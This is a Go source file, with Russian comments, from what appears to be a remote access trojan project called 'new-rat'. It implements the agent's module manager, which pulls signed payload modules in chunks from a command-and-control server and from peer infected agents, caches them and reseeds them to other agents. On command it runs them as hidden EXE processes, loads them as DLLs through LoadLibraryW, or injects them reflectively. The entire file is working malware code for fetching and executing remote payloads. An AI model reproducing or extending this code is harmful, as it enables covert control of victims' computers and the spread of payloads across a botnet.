//go:build windows

package agent

// Менеджер модулей этапа M1: качанки из роя (docs/SWARM.md), проверка подписи и
// дерева хэшей, локальный кэш для раздачи. Запуск кода модулей — M3.

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"github.com/P0leno/new-rat/agent/internal/blake3"
	"github.com/P0leno/new-rat/agent/internal/c2"
)

// moduleInfo — что агент знает о модуле.
type moduleInfo struct {
	ID        string
	Version   string
	Kind      string
	ChunkSize int
	Size      int64
	Tree      string
	Have      [][]byte // валидные чанки по индексу
	Saved     bool     // целиком скачан и проверен
	Serving   bool
	LastErr   string
}

type moduleMgr struct {
	mu      sync.Mutex
	mods    map[string]*moduleInfo
	dir     string
	servers []string // запасные адреса сервера (веб-сиды)
}

var modmgr = &moduleMgr{mods: map[string]*moduleInfo{}}

func modDir() string {
	if dir, err := appDataDir(); err == nil {
		return filepath.Join(dir, "mods")
	}
	return "mods"
}

func (m *moduleMgr) init(cf Config) {
	m.dir = modDir()
	m.servers = append([]string{cf.ServerURL}, cf.Servers...)
}

func (m *moduleMgr) dump() []map[string]any {
	m.mu.Lock()
	defer m.mu.Unlock()
	out := make([]map[string]any, 0, len(m.mods))
	for _, md := range m.mods {
		have := 0
		for _, ch := range md.Have {
			if ch != nil {
				have++
			}
		}
		out = append(out, map[string]any{
			"id": md.ID, "version": md.Version, "size": md.Size,
			"chunks": have, "saved": md.Saved, "serving": md.Serving, "error": md.LastErr, "kind": md.Kind,
		})
	}
	sort.Slice(out, func(i, j int) bool { return out[i]["id"].(string) < out[j]["id"].(string) })
	return out
}

// treeRoot — корень дерева Меркла над уже имеющимися чанками (nil-чанки пропускаются).
func treeRoot(chunks [][]byte) (string, int) {
	var level [][]byte
	for _, ch := range chunks {
		if ch != nil {
			h := blake3.Sum256(ch)
			level = append(level, h[:])
		}
	}
	n := len(level)
	if n == 0 {
		return "", 0
	}
	for len(level) > 1 {
		next := make([][]byte, 0, (len(level)+1)/2)
		for i := 0; i < len(level); i += 2 {
			r := level[i]
			if i+1 < len(level) {
				r = level[i+1]
			}
			h := blake3.Sum256(append(append([]byte{}, level[i]...), r...))
			next = append(next, h[:])
		}
		level = next
	}
	return hex.EncodeToString(level[0]), n
}

func verifyManifest(m *c2.ModuleManifest) error {
	pub, err := base64.StdEncoding.DecodeString(m.Pub)
	if err != nil || len(pub) != ed25519.PublicKeySize {
		return errors.New("manifest: bad pub")
	}
	sig, err := base64.StdEncoding.DecodeString(m.Sig)
	if err != nil {
		return errors.New("manifest: bad sig")
	}
	raw, err := json.Marshal(struct {
		ChunkSize int    `json:"chunk_size"`
		Chunks    int    `json:"chunks"`
		Kind      string `json:"kind"`
		ModuleID  string `json:"module_id"`
		Name      string `json:"name"`
		Pub       string `json:"pub"`
		Size      int64  `json:"size"`
		TreeHash  string `json:"tree_hash"`
		Version   string `json:"version"`
	}{m.ChunkSize, m.Chunks, m.Kind, m.ModuleID, m.Name, m.Pub, m.Size, m.TreeHash, m.Version})
	if err != nil {
		return err
	}
	if !ed25519.Verify(pub, raw, sig) {
		return errors.New("manifest: подпись не сходится")
	}
	return nil
}

// manifestHashes — разбор base64-списка хэшей из подписанного манифеста.
func manifestHashes(m *c2.ModuleManifest) ([]string, error) {
	raw, err := base64.StdEncoding.DecodeString(m.Hashes)
	if err != nil {
		return nil, errors.New("manifest: hashes")
	}
	var hashes []string
	if err := json.Unmarshal(raw, &hashes); err != nil || len(hashes) != m.Chunks {
		return nil, errors.New("manifest: хэшей не столько же, сколько чанков")
	}
	return hashes, nil
}

// ensure скачивает модуль: чанки у сервера, при их отсутствии — у сидов-агентов.
func (m *moduleMgr) ensure(client *c2.Client, agentID, moduleID string) ([]byte, error) {
	m.mu.Lock()
	md := m.mods[moduleID]
	dir := m.dir
	servers := append([]string{}, m.servers...)
	m.mu.Unlock()
	if md != nil && md.Saved {
		return os.ReadFile(filepath.Join(dir, localName(moduleID, md.Kind)))
	}

	meta, err := client.ModuleMeta(moduleID)
	if err != nil {
		return nil, err
	}
	if err := verifyManifest(&meta.Manifest); err != nil {
		return nil, err
	}
	hashes, err := manifestHashes(&meta.Manifest)
	if err != nil {
		return nil, err
	}
	// прежняя попытка: докачиваем только недостающее
	m.mu.Lock()
	if m.mods[moduleID] == nil {
		m.mods[moduleID] = &moduleInfo{
			ID: meta.Manifest.ModuleID, Version: meta.Manifest.Version, Kind: meta.Manifest.Kind,
			ChunkSize: meta.Manifest.ChunkSize,
			Size:      meta.Manifest.Size, Tree: meta.Manifest.TreeHash,
			Have: make([][]byte, meta.Manifest.Chunks),
		}
	}
	md = m.mods[moduleID]
	m.mu.Unlock()

	for i := 0; i < meta.Manifest.Chunks; i++ {
		m.mu.Lock()
		have := md.Have[i]
		m.mu.Unlock()
		if have != nil {
			continue
		}
		want := hashes[i]
		var data []byte
		var ferr error
		// 1) у сервера
		if meta.ServerHas {
			data, ferr = client.FetchChunk(moduleID, i)
			if ferr == nil && blake3.Hex(data) != want {
				ferr = errors.New("bad hash")
			}
		}
		// 2) у сидов с публичным адресом, 3) запасные веб-сиды
		if ferr != nil {
			for _, peer := range meta.Peers[strconv.Itoa(i)] {
				if peer.Base == "" {
					continue
				}
				data, ferr = client.FetchChunkFrom(moduleID, i, strings.TrimRight(peer.Base, "/"), "")
				if ferr == nil && blake3.Hex(data) == want {
					break
				}
			}
			if ferr != nil {
				for _, srv := range servers {
					data, ferr = client.FetchChunkFrom(moduleID, i, strings.TrimRight(srv, "/"), "")
					if ferr == nil && blake3.Hex(data) == want {
						break
					}
				}
			}
		}
		if ferr != nil || blake3.Hex(data) != want {
			md.LastErr = fmt.Sprintf("чанк %d: %v", i, ferr)
			return nil, errors.New(md.LastErr)
		}
		m.mu.Lock()
		md.Have[i] = data
		m.mu.Unlock()
	}

	// полная проверка дерева перед сборкой
	root, n := treeRoot(md.Have)
	if n != meta.Manifest.Chunks || root != meta.Manifest.TreeHash {
		md.LastErr = "дерево хэшей не сходится"
		return nil, errors.New(md.LastErr)
	}
	var buf bytes.Buffer
	for _, ch := range md.Have {
		buf.Write(ch)
	}
	if int64(buf.Len()) != meta.Manifest.Size {
		md.LastErr = "размер не сходится"
		return nil, errors.New(md.LastErr)
	}
	if err := writeLocal(dir, moduleID, md.Kind, buf.Bytes()); err != nil {
		md.LastErr = "запись: " + err.Error()
		return nil, errors.New(md.LastErr)
	}
	md.Saved, md.Serving = true, true
	serveAdd(md.ID, filepath.Join(dir, localName(md.ID, md.Kind)), md.ChunkSize, md.Tree)
	// сообщаем серверу, что держим все чанки
	go func() {
		idx := make([]int, meta.Manifest.Chunks)
		for i := range idx {
			idx[i] = i
		}
		if err := client.Announce(agentID, moduleID, idx); err != nil {
			log.Printf("announce %s: %v", moduleID, err)
		}
	}()
	return buf.Bytes(), nil
}

// fetch — задача cmd=module: {"module_id","url"?}; download — вернуть hex данных модуля.
func (m *moduleMgr) fetch(client *c2.Client, agentID string, args json.RawMessage) (map[string]any, error) {
	var req struct {
		ModuleID string `json:"module_id"`
		URL      string `json:"url"`
	}
	if err := json.Unmarshal(args, &req); err != nil {
		return nil, errors.New("module: expected {module_id}")
	}
	if req.ModuleID == "" {
		return map[string]any{"modules": m.dump()}, nil
	}
	start := time.Now()
	data, err := m.ensure(client, agentID, req.ModuleID)
	if err != nil {
		return nil, err
	}
	_ = client.Serve(agentID, c2Base(nil))
	sum := blake3.Sum256(data)
	return map[string]any{
		"module_id": req.ModuleID,
		"size":      len(data),
		"sha256":    hex.EncodeToString(sum[:]),
		"ms":        time.Since(start).Milliseconds(),
	}, nil
}

// writeLocal — кэш на диске; exe получает .exe, dll — .dll.
func writeLocal(dir, moduleID, kind string, data []byte) error {
	if err := os.MkdirAll(dir, 0700); err != nil {
		return err
	}
	return os.WriteFile(filepath.Join(dir, localName(moduleID, kind)), data, 0700)
}

func localName(id, kind string) string {
	if kind == "exe" || kind == "dll" {
		return id + "." + kind
	}
	return id + ".bin"
}

// act — cmd=module_run: скачать (если нет) и выполнить модуль.
func (m *moduleMgr) act(client *c2.Client, agentID string, args json.RawMessage) (map[string]any, error) {
	var req struct {
		ModuleID string `json:"module_id"`
	}
	if err := json.Unmarshal(args, &req); err != nil || req.ModuleID == "" {
		return nil, errors.New("module_run: expected {module_id}")
	}
	meta, err := client.ModuleMeta(req.ModuleID)
	if err != nil {
		return nil, err
	}
	if err := verifyManifest(&meta.Manifest); err != nil {
		return nil, err
	}
	data, err := m.ensure(client, agentID, req.ModuleID)
	if err != nil {
		return nil, err
	}
	out := map[string]any{"module_id": req.ModuleID, "kind": meta.Manifest.Kind}
	start := time.Now()
	switch meta.Manifest.Kind {
	case "reflect":
		var io injectOpts
		_ = json.Unmarshal(args, &io)
		if io.Export == "" {
			io.Export = "Run"
		}
		r, err := injectModuleOpts(data, io)
		if err != nil {
			return nil, err
		}
		b, _ := json.Marshal(r)
		out["output"] = string(b)
	case "dll":
		s, err := runDLL(data, req.ModuleID)
		if err != nil {
			return nil, err
		}
		out["output"] = s
	case "exe", "":
		s, code, err := runExe(data, req.ModuleID)
		out["output"], out["exit"] = s, code
		if err != nil {
			out["note"] = err.Error()
		}
	default:
		return nil, fmt.Errorf("module_run: неизвестный kind %q", meta.Manifest.Kind)
	}
	out["ms"] = time.Since(start).Milliseconds()
	return out, nil
}

// runExe — модуль как процесс, вывод собирается до 64 КБ, таймаут 5 мин.
func runExe(data []byte, moduleID string) (string, int, error) {
	dir, err := os.MkdirTemp("", "newrat-mod-")
	if err != nil {
		return "", 0, err
	}
	defer os.RemoveAll(dir)
	path := filepath.Join(dir, moduleID+".exe")
	if err := os.WriteFile(path, data, 0700); err != nil {
		return "", 0, err
	}
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	cmd := exec.CommandContext(ctx, path)
	cmd.SysProcAttr = hiddenAttr()
	var buf bytes.Buffer
	cmd.Stdout = &buf
	cmd.Stderr = &buf
	err = cmd.Run()
	code := 0
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			code = ee.ExitCode()
			err = nil
		}
	}
	if ctx.Err() == context.DeadlineExceeded {
		err = errors.New("таймаут 5 мин")
	}
	return tailUTF8(buf.String(), maxShellOut), code, err
}

var procLoadLibraryW = syscall.NewLazyDLL("kernel32.dll").NewProc("LoadLibraryW")

// runDLL — LoadLibrary + экспорт Run() (рефлективный лоадер — M5).
func runDLL(data []byte, moduleID string) (string, error) {
	dir, err := os.MkdirTemp("", "newrat-mod-")
	if err != nil {
		return "", err
	}
	// не удаляем каталог: DLL остаётся загруженной
	path := filepath.Join(dir, moduleID+".dll")
	if err := os.WriteFile(path, data, 0700); err != nil {
		return "", err
	}
	p, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return "", err
	}
	h, _, callErr := procLoadLibraryW.Call(uintptr(unsafe.Pointer(p)))
	if h == 0 {
		return "", fmt.Errorf("LoadLibrary: %v", callErr)
	}
	proc, err := syscall.GetProcAddress(syscall.Handle(h), "Run")
	if err != nil {
		return fmt.Sprintf("загружена (без Run: %v)", err), nil
	}
	r1, _, _ := syscall.SyscallN(proc)
	return fmt.Sprintf("загружена, Run() = %d", r1), nil
}
